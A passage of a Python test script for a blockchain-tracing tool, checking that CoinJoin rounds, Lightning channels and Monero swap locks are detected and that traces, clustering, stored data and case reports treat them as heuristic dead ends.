      set(rounds60.values()) == {"whirlpool", "wasabi1", "wasabi2", "equal-output"}, str(rounds60))
check("every real round is recognised as its protocol",
      all(got60[t] == p for t, p in rounds60.items()),
      str({t[:12]: (p, got60[t]) for t, p in rounds60.items() if got60[t] != p}))
check("no crocs-muni false positive is recognised as the protocol it is listed for",
      len(falses60) >= 6 and all(got60[t] != p for t, p in falses60.items()),
      str({t[:12]: (p, got60[t]) for t, p in falses60.items() if got60[t] == p}))
check("every fixture of a listed false positive is in the shipped exclusion list",
      all(t[:16] in cj59.known_false()[p] for t, p in falses60.items()))
check("exclusion list loaded: Wasabi 1 and Wasabi 2 ids from crocs-muni",
      len(cj59.known_false()["wasabi1"]) > 800 and len(cj59.known_false()["wasabi2"]) > 4000)
# without the list, the published rules alone call most of these false positives rounds
cache60 = cj59.known_false
cj59.known_false = lambda: {}
try:
    bare60 = {t: (cj59.detect(json60.loads((FX60 / f"{t}.json").read_text(encoding="utf-8"))) or {}).get("protocol")
              for t in falses60}
finally:
    cj59.known_false = cache60
check("the list is what keeps them out: rules alone match at least five of them",
      sum(1 for t, p in falses60.items() if bare60[t] == p) >= 5, str(bare60))


section("61. CoinJoin transfers are not payments: kind 'coinjoin' on Bitcoin rows (add-coinjoin-detector 2.1)")
from chainrecon import funder as funder61, analysis as analysis61, verify as verify61
ME61, FUND61, TO61 = "bc1qme" + "q" * 36, "bc1qfunder" + "q" * 32, "bc1qpayee" + "q" * 33


def hist61():
    """ME: funded once, mixes 0.0105 BTC in a Whirlpool round, gets a post-mix output of
    another round, and pays one ordinary address. Newest first, like Esplora."""
    pay = tx59([20_000_000], [5_000_000, 14_990_000], height=800_010)
    pay["vin"][0]["prevout"]["scriptpubkey_address"] = ME61
    pay["vout"][0]["scriptpubkey_address"] = TO61
    pay["vout"][1]["scriptpubkey_address"] = ME61
    mixin = tx59([POOL59 + 50_000, POOL59, POOL59 + 20_000, POOL59, POOL59 + 90_000], [POOL59] * 5, height=800_005)
    mixin["vin"][0]["prevout"]["scriptpubkey_address"] = ME61
    remix = tx59([POOL59] * 5, [POOL59] * 5, height=800_006)
    remix["vout"][2]["scriptpubkey_address"] = ME61
    fund = tx59([60_000_000], [21_050_000, 38_940_000], height=800_000)
    fund["vin"][0]["prevout"]["scriptpubkey_address"] = FUND61
    fund["vout"][0]["scriptpubkey_address"] = ME61
    out = [pay, remix, mixin, fund]
    for i, t in enumerate(out):
        t["txid"] = f"{i + 61:064x}"
        t["status"]["block_time"] = 1_700_000_000 + (len(out) - i) * 600
    return out


H61 = hist61()
saved61 = {n: getattr(bitcoin, n) for n in ("transfers", "change", "raw_txs", "stats")}
store61 = chains.USE_STORE
bitcoin.transfers, bitcoin.change = REAL_UTXO["transfers"], REAL_UTXO["change"]
bitcoin.raw_txs = lambda address, max_txs=500, chain="btc": H61
try:
    chains.USE_STORE = False
    rows61 = bitcoin.transfers(ME61, 100)
    cj61 = [r for r in rows61 if r.get("kind") == "coinjoin"]
    check("rows of both rounds carry kind/coinjoin/confidence/denomination",
          {r["hash"] for r in cj61} == {H61[1]["txid"], H61[2]["txid"]}
          and all((r["coinjoin"], r["confidence"], r["denomination"]) == ("whirlpool", "high", POOL59) for r in cj61),
          str(cj61[:2]))
    check("ordinary rows carry no kind",
          all(not r.get("kind") for r in rows61 if r["hash"] in (H61[0]["txid"], H61[3]["txid"])))
    check("on Litecoin the same transactions are not checked",
          not any(r.get("kind") for r in bitcoin.transfers(ME61, 100, chain="ltc")))
    out61 = chains.flows(ME61, "btc", 50, "out")
    in61 = chains.flows(ME61, "btc", 50, "in")
    check("flows out: only the ordinary payee, no round participant",
          [a for a, _, _ in out61] == [TO61], str(out61))
    check("flows in: only the real funder, no other round input",
          [a for a, _, _ in in61] == [FUND61], str(in61))
    ff61 = funder61.first_funder(ME61, "btc")
    check("first funder is the real funder, not a round participant",
          ff61 and ff61["funder"] == FUND61, str(ff61))
    src61 = analysis61.collect_sources(ME61, "btc", depth=1)
    check("sources list no round participant",
          [r["address"] for r in src61] == [FUND61], str([r["address"] for r in src61]))
    check("the rows stay in the history with their values",
          abs(sum(r["value"] for r in cj61 if r["from"] == ME61) - 0.05 * 1_050_000 / 5_160_000) < 1e-12
          and abs(sum(r["value"] for r in cj61 if r["to"] == ME61) - 0.01) < 1e-12,
          str([(r["from"][:8], r["to"][:8], r["value"]) for r in cj61][:3]))
    # the chain's own totals, straight from the raw transactions
    rec61 = sum(o["value"] for t in H61 for o in t["vout"] if o["scriptpubkey_address"] == ME61) / bitcoin.SATS
    snt61 = sum(v["prevout"]["value"] for t in H61 for v in t["vin"]
                if v["prevout"]["scriptpubkey_address"] == ME61) / bitcoin.SATS
    bitcoin.stats = lambda address, chain="btc": {"received": rec61, "sent": snt61, "balance": rec61 - snt61,
                                                  "tx_count": len(H61), "funded_outputs": None}
    v61 = verify61.reconcile(ME61, "btc")
    check("verify reconciles against the chain's totals with CoinJoin rows in the history",
          v61["status"] == "verified", str(v61["checks"]) + str(v61["notes"]))
finally:
    for n, f in saved61.items():
        setattr(bitcoin, n, f)
    chains.USE_STORE = store61


section("62. Store keeps CoinJoin marks; an old store reads Bitcoin again (add-coinjoin-detector 2.2)")
import sqlite3 as sqlite62
real62 = store.DB_PATH
store.DB_PATH = Path60(tempfile.mkdtemp(prefix="cr62-")) / "transfers.sqlite"
try:
    # a store as version 7 left it: no coinjoin columns, one row per chain
    c62 = sqlite62.connect(store.DB_PATH)
    c62.executescript("""
        CREATE TABLE transfers (id TEXT PRIMARY KEY, chain TEXT NOT NULL, tx_hash TEXT, from_addr TEXT,
            to_addr TEXT, value REAL, symbol TEXT, contract TEXT, ts INTEGER, fee_share REAL,
            memo TEXT, kind TEXT, internal INTEGER);
        CREATE TABLE fetched (chain TEXT NOT NULL, address TEXT NOT NULL, asset TEXT NOT NULL DEFAULT '',
            fetched_at INTEGER, rows INTEGER, complete INTEGER, PRIMARY KEY (chain, address, asset));
        INSERT INTO transfers VALUES ('b','btc','h1','bc1qa','bc1qb',1.0,'BTC','',1,0,NULL,NULL,NULL);
        INSERT INTO transfers VALUES ('t','ton','h2','EQa','EQb',2.0,'TON','',1,0,NULL,NULL,NULL);
        INSERT INTO transfers VALUES ('e','eth','h3','0xa','0xb',3.0,'ETH','',1,0,NULL,NULL,NULL);
        INSERT INTO fetched VALUES ('btc','bc1qa','',1,1,1);
        INSERT INTO fetched VALUES ('eth','0xa','',1,1,1);
        PRAGMA user_version=7;
    """)
    c62.commit()
    c62.close()
    st62 = store.stats()
    c62 = sqlite62.connect(store.DB_PATH)
    left62 = sorted(r[0] for r in c62.execute("SELECT chain FROM transfers"))
    fetched62 = sorted(r[0] for r in c62.execute("SELECT chain FROM fetched"))
    cols62 = [r[1] for r in c62.execute("PRAGMA table_info(transfers)")]
    ver62 = c62.execute("PRAGMA user_version").fetchone()[0]
    c62.close()
    check("old store: Bitcoin rows and fetch marks dropped, TON and Ethereum rows kept",
          left62 == ["eth", "ton"] and fetched62 == ["eth"], f"{left62} {fetched62}")
    check("new columns coinjoin, confidence, denomination; version 8 or later",
          {"coinjoin", "confidence", "denomination"} <= set(cols62) and ver62 >= 8, f"{cols62} {ver62}")
    store.save("btc", ME61, rows61)
    back62 = store.load("btc", ME61, native_symbol="BTC")
    cjb62 = [r for r in back62 if r.get("kind") == "coinjoin"]
    check("round-trip keeps kind, coinjoin, confidence, denomination",
          len(cjb62) == len(cj61) and all((r["coinjoin"], r["confidence"], r["denomination"])
                                          == ("whirlpool", "high", POOL59) for r in cjb62)
          and not any(r.get("coinjoin") for r in back62 if not r.get("kind")), str(cjb62[:1]))
    so62 = store.sources_of("btc", [ME61])
    check("case-wide sources from the store skip round participants",
          [r["address"] for r in so62] == [FUND61], str(so62))
    other62 = next(r["to"] for r in cj61 if r["from"] == ME61)
    check("a stored path does not run through a CoinJoin round",
          store.path_exists("btc", ME61, other62) is None and store.path_exists("btc", ME61, TO61) == [ME61, TO61])
finally:
    store.DB_PATH = real62


section("63. Trace stops at a CoinJoin and says so: tree, graph, export, backward, offline (add-coinjoin-detector 3.1)")
from chainrecon import trace as trace63, export as export63, prices as prices63
from rich.console import Console as Console63
import io as io63
# ME mixes in two Whirlpool rounds and pays one ordinary address; TO pays nobody
mix2_63 = tx59([POOL59 + 30_000, POOL59, POOL59 + 10_000, POOL59, POOL59 + 5_000], [POOL59] * 5, height=800_007)
mix2_63["vin"][0]["prevout"]["scriptpubkey_address"] = ME61
mix2_63["txid"] = f"{99:064x}"
mix2_63["status"]["block_time"] = 1_700_000_000 + 2_500
H63 = [H61[0], mix2_63] + H61[1:]
saved63 = {n: getattr(bitcoin, n) for n in ("transfers", "raw_txs")}
store63, off63, price63 = chains.USE_STORE, chains.OFFLINE, prices63.native_price
bitcoin.transfers = REAL_UTXO["transfers"]
bitcoin.raw_txs = lambda address, max_txs=500, chain="btc": H63 if address == ME61 else []
prices63.native_price = lambda chain: None
store63_path = store.DB_PATH
store.DB_PATH = Path60(tempfile.mkdtemp(prefix="cr63-")) / "transfers.sqlite"
try:
    chains.USE_STORE = True


    def text63(tree):
        c = Console63(record=True, width=220, file=io63.StringIO())
        c.print(tree)
        return c.export_text()

    tree63, find63 = trace63.build(ME61, "btc", 2, 5)
    t63 = text63(tree63)
    want63 = "CoinJoin (Whirlpool, 0.01 BTC, 2 tx) — trail obscured, not followed [heuristic: coinjoin]"
    check("tree: one CoinJoin step for both Whirlpool rounds", t63.count(want63) == 1, t63)
    check("tree: the ordinary payee is followed; no round participant appears",
          TO61[:10] in t63 and not any(o["scriptpubkey_address"] in t63
                                      for t in (H63[1], H63[3]) for o in t["vout"]), t63)
    cjf63 = [f for f in find63 if f.get("method") == "coinjoin"]
    check("findings: one heuristic coinjoin entry with protocol, confidence, value, txids, risk 0",
          len(cjf63) == 1 and heuristics.is_heuristic(cjf63[0])
          and (cjf63[0]["protocol"], cjf63[0]["confidence"], cjf63[0]["risk"], cjf63[0]["tx_count"])
          == ("whirlpool", "high", 0, 2)
          and set(cjf63[0]["txids"]) == {H63[1]["txid"], H63[3]["txid"]}
          and abs(cjf63[0]["value_reached"] - (0.05 * 1_030_000 / 5_045_000 + 0.05 * 1_050_000 / 5_160_000)) < 1e-8,
          str(cjf63))
    g63 = trace63.build_graph(ME61, "btc", 2, 5)
    cjn63 = [n for n in g63["nodes"] if n["type"] == "coinjoin"]
    cje63 = [e for e in g63["edges"] if e["to"].startswith("coinjoin:")]
    check("graph: a terminal coinjoin node with protocol and confidence",
          len(cjn63) == 1 and cjn63[0]["terminal"] and cjn63[0]["protocol"] == "whirlpool"
          and cjn63[0]["confidence"] == "high" and cjn63[0]["id"] == f"coinjoin:whirlpool:{ME61}", str(cjn63))
    check("graph: an edge from the address to it with value and tx count",
          len(cje63) == 1 and cje63[0]["from"] == ME61 and cje63[0]["tx"] == 2
          and abs(cje63[0]["value"] - cjf63[0]["value_reached"]) < 1e-8, str(cje63))
    check("graph: no round participant is a node",
          {n["id"] for n in g63["nodes"]} == {ME61, TO61, f"coinjoin:whirlpool:{ME61}"}, str([n["id"] for n in g63["nodes"]]))
    gml63 = export63.render(g63, "btc", "graphml")
    csv63 = export63.render(g63, "btc", "csv")
    check("GraphML and CSV export name the node kind coinjoin and link a round transaction",
          ">coinjoin<" in gml63 and ",coinjoin," in csv63
          and f"mempool.space/tx/{H63[1]['txid']}" in csv63 + gml63, csv63)
    # backward: ME received a post-mix output of another round
    back63 = text63(trace63.build_tree(ME61, "btc", 2, 5, direction="in"))
    check("backward trace: the round is where the trail ends; only the real funder is followed",
          "CoinJoin (Whirlpool, 0.01 BTC, 1 tx) — trail obscured, not followed [heuristic: coinjoin]" in back63
          and FUND61[:10] in back63
          and not any(v["prevout"]["scriptpubkey_address"] in back63 for v in H63[2]["vin"]), back63)
    gin63 = trace63.build_graph(ME61, "btc", 1, 5, direction="in")
    check("backward graph: the edge runs from the CoinJoin node to the address",
          any(e["from"] == f"coinjoin:whirlpool:{ME61}" and e["to"] == ME61 for e in gin63["edges"]), str(gin63["edges"]))
    # offline: the same steps from the store, with the network gone
    chains.OFFLINE = True
    bitcoin.raw_txs = dead
    off63 = text63(trace63.build_tree(ME61, "btc", 2, 5))
    check("offline: the same CoinJoin step from stored rows, no request", want63 in off63, off63)
    check("a token trace or another chain shows no CoinJoin step",
          trace63.coinjoin_steps(ME61, "ltc") == [] and trace63.coinjoin_steps(ME61, "btc", asset={"contract": "x"}) == [])
finally:
    for n, f in saved63.items():
        setattr(bitcoin, n, f)
    chains.USE_STORE, chains.OFFLINE, prices63.native_price = store63, off63, price63
    store.DB_PATH = store63_path


section("64. Common-input clustering skips CoinJoin rounds (add-coinjoin-detector 3.2)")
import chainrecon.cli as cli64
A64 = "bc1qcosigner" + "q" * 30
co64 = tx59([3_000_000, 2_000_000], [4_900_000], height=800_100)
co64["vin"][0]["prevout"]["scriptpubkey_address"] = ME61
co64["vin"][1]["prevout"]["scriptpubkey_address"] = A64
w2_64 = tx59(sorted(range(2_000_000, 2_000_000 + 81 * 7919, 7919), reverse=True), outs59, height=800_200)
w2_64["vin"][40]["prevout"]["scriptpubkey_address"] = ME61
check("the fixture round is a Wasabi 2 round with 80 other inputs",
      (cj59.detect(w2_64) or {}).get("protocol") == "wasabi2" and len(w2_64["vin"]) == 81)
saved64 = bitcoin.raw_txs
bitcoin.raw_txs = lambda address, max_txs=500, chain="btc": [w2_64, co64]
try:
    peers64, skipped64 = bitcoin.cluster(ME61)
    check("cluster: only the ordinary co-signer, one CoinJoin skipped",
          peers64 == [(A64, 1)] and skipped64 == 1, f"{peers64[:3]} {skipped64}")
    out64 = " ".join(CliRunner().invoke(cli64.app, ["cluster", ME61, "--chain", "btc"]).output.split())
    check("cli cluster lists A and says it skipped the round",
          A64[:10] in out64 and "skipped 1 CoinJoin transaction (heuristic: coinjoin)" in out64
          and w2_64["vin"][0]["prevout"]["scriptpubkey_address"][:10] not in out64, out64[-400:])
    ltc64 = " ".join(CliRunner().invoke(cli64.app, ["cluster", ME61, "--chain", "ltc"]).output.split())
    check("on Litecoin the round is not detected, and the output says so",
          "CoinJoin transactions are not detected on Litecoin" in ltc64, ltc64[-300:])
    check("Dogecoin says the same", "not detected on Dogecoin" in render.coinjoin_cluster_note("doge", 0))
finally:
    bitcoin.raw_txs = saved64


section("65. Case files list CoinJoin findings as heuristics; no label, no risk (add-coinjoin-detector 3.3)")
from chainrecon import report as report65, investigate as inv65
import json as json65
w2_65 = json65.loads(json65.dumps(w2_64))
w2_65["txid"] = f"{65:064x}"
w2_65["status"]["block_time"] = 1_700_000_000 + 5_000
H65 = [w2_65, H61[0], H61[3]]
saved65 = {n: getattr(bitcoin, n) for n in ("transfers", "raw_txs", "stats", "balance")}
state65 = (chains.USE_STORE, chains.OFFLINE, prices63.native_price, store.DB_PATH)
bitcoin.transfers = REAL_UTXO["transfers"]
bitcoin.stats = lambda address, chain="btc": {"received": 0.0, "sent": 0.0, "balance": 0.0,
                                              "tx_count": 3, "funded_outputs": None}
bitcoin.balance = lambda address, chain="btc": 0.0
prices63.native_price = lambda chain: None
chains.USE_STORE = True


def case65(history):
    store.DB_PATH = Path60(tempfile.mkdtemp(prefix="cr65-")) / "transfers.sqlite"
    bitcoin.raw_txs = lambda address, max_txs=500, chain="btc": history if address == ME61 else []
    chains.OFFLINE = False
    out = Path60(tempfile.mkdtemp(prefix="cr65r-"))
    p = report65.generate(ME61, "btc", 2, 5, out)
    return (p["md"].read_text(encoding="utf-8"), p["html"].read_text(encoding="utf-8"),
            json65.loads(p["json"].read_text(encoding="utf-8")))


try:
    md65, html65, js65 = case65(H65)
    want65 = "CoinJoin (Wasabi 2.x, confidence high) — heuristic: coinjoin"
    check("Markdown: the finding with method, description and transaction id",
          want65 in md65 and heuristics.METHODS["coinjoin"] in md65 and w2_65["txid"][:16] in md65
          and "## Key findings" in md65 and md65.index(want65) > md65.index("## Key findings"), md65[:1500])
    check("HTML: the same, escaped, with its transaction linked",
          want65 in html65 and f"mempool.space/tx/{w2_65['txid']}" in html65
          and "Where the trail is obscured" in html65 and "coinjoin:" not in html65.split("<svg")[0][-2000:], "")
    cjf65 = [f for f in js65["key_findings"] if f.get("method") == "coinjoin"]
    check("JSON: kind heuristic, method coinjoin, protocol, confidence, txids, risk 0",
          len(cjf65) == 1 and cjf65[0]["kind"] == "heuristic" and cjf65[0]["protocol"] == "wasabi2"
          and cjf65[0]["confidence"] == "high" and cjf65[0]["txids"] == [w2_65["txid"]] and cjf65[0]["risk"] == 0,
          str(cjf65))
    check("no participant of the round is a counterparty, a graph node or a label",
          not any(c["address"] == w2_65["vout"][0]["scriptpubkey_address"] for c in js65["top_counterparties"])
          and all(not n["id"].startswith("bc1qcj") for n in js65["graph"]["nodes"])
          and not any(k.startswith("coinjoin:") or k.startswith("bc1qcj") for k in js65["label_evidence"]),
          str([c["address"] for c in js65["top_counterparties"]]))
    md0, html0, js0 = case65([H61[0], H61[3]])
    check("risk score, assessment and labels equal a run without the round",
          js65["summary"]["risk_score"] == js0["summary"]["risk_score"]
          and js65["summary"]["label"] == js0["summary"]["label"] and js65["summary"]["type"] == js0["summary"]["type"]
          and (js65["assessment"] or {}).get("risk") == (js0["assessment"] or {}).get("risk")
          and [sg["name"] for sg in (js65["assessment"] or {}).get("signals") or []]
          == [sg["name"] for sg in (js0["assessment"] or {}).get("signals") or []],
          f"{js65['summary']} {js0['summary']} {(js65['assessment'] or {}).get('risk')} {(js0['assessment'] or {}).get('risk')}")
    store.DB_PATH = Path60(tempfile.mkdtemp(prefix="cr65i-")) / "transfers.sqlite"
    bitcoin.raw_txs = lambda address, max_txs=500, chain="btc": H65 if address == ME61 else []
    g65 = inv65.build_guidance({"address": ME61, "chain": "btc", "exchanges": [], "mixers": [], "sanctioned": [],
                                "bridges": [], "coinjoins": cjf65, "findings": cjf65, "type": "unknown",
                                "freeze": [], "freeze_facts": []})
    check("investigate guidance says the trail is obscured by a CoinJoin, as a heuristic",
          "CoinJoin round (Wasabi 2.x)" in g65["headline"] and "heuristic (coinjoin)" in g65["headline"], str(g65)[:400])
    rows65 = chains.transfers(ME61, "btc")
    c65 = Console63(record=True, width=220, file=io63.StringIO())
    c65.print(render.profile_rows_table(ME61, "btc", 0.0, rows65, None, "BTC"))
    c65.print(render.counterparties_rows_table(ME61, "btc", rows65))
    prof65 = c65.export_text()
    check("profile: transfers exclude the round, the round is counted apart, no participant listed",
          __import__("re").search(r"Transfers \(fetched\)\s*│\s*2\s", prof65) is not None
          and "CoinJoin rounds" in prof65 and "1 (heuristic: coinjoin" in prof65 and "bc1qcj" not in prof65, prof65)
    off65 = offramp.detect(ME61, "btc") if hasattr(offramp, "detect") else None
    check("off-ramp detection ignores the round's rows", off65 is None, str(off65))
    part65 = w2_65["vin"][0]["prevout"]["scriptpubkey_address"]
    why65 = " ".join(CliRunner().invoke(cli64.app, ["labels", "why", part65]).output.split())
    check("labels why shows no CoinJoin label for a participant",
          "coinjoin" not in why65.lower() and labels.lookup(part65) is None, why65[-300:])
finally:
    for n, f in saved65.items():
        setattr(bitcoin, n, f)
    chains.USE_STORE, chains.OFFLINE, prices63.native_price, store.DB_PATH = state65


section("66. Lightning channels and Monero swap locks are recognised from the spending script (add-trace-dead-ends 1.1)")
from chainrecon import deadend as de66
K66 = ["02" + "11" * 32, "03" + "22" * 32, "02" + "33" * 32]   # ascending
CH66 = "bc1qchannel66"


def ms66(*keys, m=2):
    n = len(keys)
    return " ".join([f"OP_PUSHNUM_{m}"] + sum([["OP_PUSHBYTES_33", k] for k in keys], [])
                    + [f"OP_PUSHNUM_{n}", "OP_CHECKMULTISIG"])


def hist66(asm, locktime=0, sequence=0xFFFFFFFD, kind="v0_p2wsh", addr=CH66):
    fund = {"txid": "f" * 64, "locktime": 0, "vin": [],
            "vout": [{"scriptpubkey_address": addr, "scriptpubkey_type": kind, "value": 5_000_000}]}
    spend = {"txid": "c" * 64, "locktime": locktime,
             "vin": [{"prevout": {"scriptpubkey_address": addr, "scriptpubkey_type": kind, "value": 5_000_000},
                      "inner_witnessscript_asm": asm, "sequence": sequence}],
             "vout": [{"scriptpubkey_address": "bc1qpeer66", "scriptpubkey_type": "v0_p2wpkh", "value": 4_990_000}]}
    return [spend, fund]


SWAP66 = f"OP_PUSHBYTES_33 {K66[1]} OP_CHECKSIGVERIFY OP_PUSHBYTES_33 {K66[0]} OP_CHECKSIG"
d66 = de66.detect(CH66, hist66(ms66(K66[0], K66[1]), locktime=0x20ABCDEF, sequence=0x80123456))
check("force close (sorted 2-of-2, locktime 0x20…, sequence 0x80…) → lightning-channel, high, txids",
      d66 == {"method": "lightning-channel", "confidence": "high",
              "funding_txids": ["f" * 64], "closing_txids": ["c" * 64]}, str(d66))
d66 = de66.detect(CH66, hist66(ms66(K66[0], K66[1])))
check("cooperative close (no commitment markers) → lightning-channel, medium",
      d66 and (d66["method"], d66["confidence"]) == ("lightning-channel", "medium"), str(d66))
check("only one marker (locktime 0x20…, ordinary sequence) → medium",
      (de66.detect(CH66, hist66(ms66(K66[0], K66[1]), locktime=0x20000001)) or {}).get("confidence") == "medium")
d66 = de66.detect(CH66, hist66(SWAP66))
check("swap lock (<A> CHECKSIGVERIFY <B> CHECKSIG) → xmr-atomic-swap, medium",
      d66 and (d66["method"], d66["confidence"], d66["closing_txids"]) == ("xmr-atomic-swap", "medium", ["c" * 64]),
      str(d66))
check("2-of-3 multisig → no match", de66.detect(CH66, hist66(ms66(*K66))) is None)
check("2-of-2 with keys not ascending → no match", de66.detect(CH66, hist66(ms66(K66[1], K66[0]))) is None)
check("2-of-2 with the same key twice → no match", de66.detect(CH66, hist66(ms66(K66[0], K66[0]))) is None)
check("single-key P2WSH (<A> CHECKSIG) → no match",
      de66.detect(CH66, hist66(f"OP_PUSHBYTES_33 {K66[0]} OP_CHECKSIG")) is None)
check("sorted 2-of-2 script on a non-P2WSH input → no match",
      de66.detect(CH66, hist66(ms66(K66[0], K66[1]), kind="v0_p2wpkh")) is None)
check("a spend of another address does not classify this one",
      de66.detect("bc1qother66", hist66(ms66(K66[0], K66[1]))) is None)
check("unspent address (funding only) → no match from scripts", de66.detect(CH66, hist66("")[1:]) is None)
check("uncompressed / malformed keys → no match",
      de66.detect(CH66, hist66(ms66("04" + "11" * 32, K66[1]))) is None
      and de66.detect(CH66, hist66(SWAP66.replace(K66[0], "zz" * 33))) is None)
check("terminal wording comes from ChainRecon",
      de66.line("lightning-channel", "high") == "Lightning channel (confidence high) — payments inside the "
      "channel are off-chain; trail ends here [heuristic: lightning-channel]"
      and de66.line("xmr-atomic-swap", "medium") == "Monero atomic swap (confidence medium) — the other side of "
      "the trade is on Monero; trail ends here [heuristic: xmr-atomic-swap]")
check("heuristic methods 'lightning-channel' and 'xmr-atomic-swap' are known and described",
      all(m in heuristics.METHODS and heuristics.mark({}, m)["method"] == m
          for m in ("lightning-channel", "xmr-atomic-swap"))
      and "Lightning" in heuristics.describe("lightning-channel") and "Monero" in heuristics.describe("xmr-atomic-swap"))


section("67. Dead-end detector over real Lightning closes and multisig spends, offline (add-trace-dead-ends 1.2)")
import json as json67
from pathlib import Path as Path67
import requests as requests67
FX67 = Path67(__file__).resolve().parent / "tools" / "fixtures" / "deadend"
idx67 = json67.loads((FX67 / "index.json").read_text(encoding="utf-8"))
real67 = (requests67.get, requests67.Session.request)
requests67.get = requests67.Session.request = dead
try:
    got67 = {c: de66.detect(e["address"], [json67.loads((FX67 / f"{t}.json").read_text(encoding="utf-8"))
                                            for t in e["txids"]])
             for c, e in idx67.items()}
finally:
    requests67.get, requests67.Session.request = real67
check("fixtures hold the cases of design decision 7",
      set(idx67) == {"force-close", "cooperative-close", "xmr-swap", "multisig-2of3", "unsorted-2of2"}, str(sorted(idx67)))
check("every case gives the expected method and confidence",
      all((g or {}).get("method") == idx67[c]["expect"] and (g or {}).get("confidence") == idx67[c]["confidence"]
          for c, g in got67.items()),
      str({c: (idx67[c]["expect"], idx67[c]["confidence"], g and (g["method"], g["confidence"])) for c, g in got67.items()}))
check("real force close: funding and closing txids from the channel index",
      got67["force-close"]["funding_txids"] == ["f9a8ddf36fe02901ea501a3f7fb7bb896e6c1c8204f05d745760b2b0f2e2e8d1"]
      and got67["force-close"]["closing_txids"] == ["9dea7e536cc90087ce71463bfea7f4b390a287d4ab545836ae8b1a9e308e9ed2"],
      str(got67["force-close"]))
check("only the swap case is synthetic; the Lightning and multisig cases are real transactions",
      [c for c, e in idx67.items() if e.get("synthetic")] == ["xmr-swap"]
      and all(json67.loads((FX67 / f"{t}.json").read_text(encoding="utf-8"))["status"]["confirmed"]
              for c, e in idx67.items() if not e.get("synthetic") for t in e["txids"]))


section("68. Bitcoin rows carry dead-end marks; open channels from the Lightning index (add-trace-dead-ends 2.1)")
from chainrecon.fetchers import http as http68
from chainrecon import verify as verify68


def fx68(case):
    e = idx67[case]
    return e["address"], [json67.loads((FX67 / f"{t}.json").read_text(encoding="utf-8")) for t in e["txids"]][::-1]


CH68, H68 = fx68("force-close")            # newest first: closing, funding
MS68, HMS68 = fx68("multisig-2of3")
calls68 = []


def index68(url, params=None, **k):
    calls68.append((url, params))
    if "lightning" not in url:
        raise AssertionError("unexpected request " + url)
    return [{"inputs": {}, "outputs": {"0": {"id": "1", "status": 1}}} if t == H68[1]["txid"]
            else {"inputs": {}, "outputs": {}} for t in params["txId[]"]]


saved68 = {n: getattr(bitcoin, n) for n in ("transfers", "raw_txs", "stats", "change")}
store68, req68 = chains.USE_STORE, http68.request_json
bitcoin.transfers, bitcoin.change = REAL_UTXO["transfers"], REAL_UTXO["change"]
hist68 = {"h": H68}
bitcoin.raw_txs = lambda address, max_txs=500, chain="btc": hist68["h"]
http68.request_json = index68
try:
    chains.USE_STORE = False
    rows68 = bitcoin.transfers(CH68, 100)
    check("force-closed channel: every row of the address carries deadend lightning-channel, high",
          rows68 and all((r.get("deadend"), r.get("deadend_confidence")) == ("lightning-channel", "high")
                         for r in rows68), str(rows68[:1]))
    check("a spent channel needs no Lightning index lookup", calls68 == [], str(calls68))
    check("rows keep no kind and their coinjoin confidence field is untouched",
          not any(r.get("kind") or r.get("confidence") for r in rows68))
    real68 = bitcoin.dead_end
    bitcoin.dead_end = lambda a, t: None
    plain68 = bitcoin.transfers(CH68, 100)
    flows_plain68 = (chains.flows(CH68, "btc", 50, "out"), chains.flows(CH68, "btc", 50, "in"))
    bitcoin.dead_end = real68
    strip68 = lambda rs: [{k: v for k, v in r.items() if not k.startswith("deadend")} for r in rs]
    check("values, counterparties and hashes equal a run without the dead end",
          strip68(rows68) == plain68, str(plain68[:1]))
    check("chains.flows unchanged in both directions",
          (chains.flows(CH68, "btc", 50, "out"), chains.flows(CH68, "btc", 50, "in")) == flows_plain68,
          str(flows_plain68))
    rec68 = sum(o["value"] for t in H68 for o in t["vout"] if o["scriptpubkey_address"] == CH68) / bitcoin.SATS
    snt68 = sum(v["prevout"]["value"] for t in H68 for v in t["vin"]
                if v["prevout"]["scriptpubkey_address"] == CH68) / bitcoin.SATS
    bitcoin.stats = lambda address, chain="btc": {"received": rec68, "sent": snt68, "balance": rec68 - snt68,
                                                  "tx_count": len(H68), "funded_outputs": None}
    v68 = verify68.reconcile(CH68, "btc")
    check("verify reconciles the channel address as before", v68["status"] == "verified",
          str(v68["checks"]) + str(v68["notes"]))

    hist68["h"] = H68[1:]                   # funding only: the channel is still open
    rows68 = bitcoin.transfers(CH68, 100)
    check("open channel listed by the index → lightning-channel, high",
          rows68 and all((r.get("deadend"), r.get("deadend_confidence")) == ("lightning-channel", "high")
                         for r in rows68), str(rows68[:1]))
    check("the lookup sends the funding txid only, to mempool.space's Lightning path",
          len(calls68) == 1 and calls68[0][0] == "https://mempool.space/api/v1/lightning/channels/txids"
          and calls68[0][1] == {"txId[]": [H68[1]["txid"]]}, str(calls68))
    calls68.clear()
    check("unlisted unspent P2WSH → no marks",
          bitcoin.dead_end("bc1qnotlisted68", [dict(H68[1], txid="ab" * 32,
                           vout=[dict(H68[1]["vout"][0], scriptpubkey_address="bc1qnotlisted68")])]) is None
          and len(calls68) == 1)
    calls68.clear()
    hist68["h"] = HMS68
    check("an address spent with another script (2-of-3) → no marks, no lookup",
          not any(r.get("deadend") for r in bitcoin.transfers(MS68, 100)) and calls68 == [], str(calls68))
    hist68["h"] = H68[1:]
    check("Litecoin rows are not checked and nothing is asked",
          not any(r.get("deadend") for r in bitcoin.transfers(CH68, 100, chain="ltc")) and calls68 == [])
    chains.OFFLINE = True
    try:
        check("--offline: no Lightning index request", bitcoin.lightning_channels([H68[1]["txid"]]) == {}
              and calls68 == [], str(calls68))
    finally:
        chains.OFFLINE = False

    def down68(url, params=None, **k):
        raise requests67.ConnectionError("network is unavailable")
    http68.request_json = down68
    warn68 = len(bitcoin.WARNINGS)
    rows68 = bitcoin.transfers(CH68, 100)
    check("a failed lookup does not fail transfers: rows returned unmarked, one warning",
          rows68 and not any(r.get("deadend") for r in rows68) and len(bitcoin.WARNINGS) == warn68 + 1
          and "Lightning index" in bitcoin.WARNINGS[-1], str(bitcoin.WARNINGS[-1:]))

    sizes68 = []
    http68.request_json = lambda url, params=None, **k: sizes68.append(len(params["txId[]"])) or []
    bitcoin.lightning_channels([f"{i:064x}" for i in range(320)] + ["0" * 64])
    check("lookups are batched by at most 150 txids, duplicates sent once", sizes68 == [150, 150, 20], str(sizes68))
finally:
    for n, f in saved68.items():
        setattr(bitcoin, n, f)
    chains.USE_STORE, http68.request_json = store68, req68


section("69. Store keeps dead-end marks per address; an old store reads Bitcoin again (add-trace-dead-ends 2.2)")
import sqlite3 as sqlite69
real69, store69 = store.DB_PATH, chains.USE_STORE
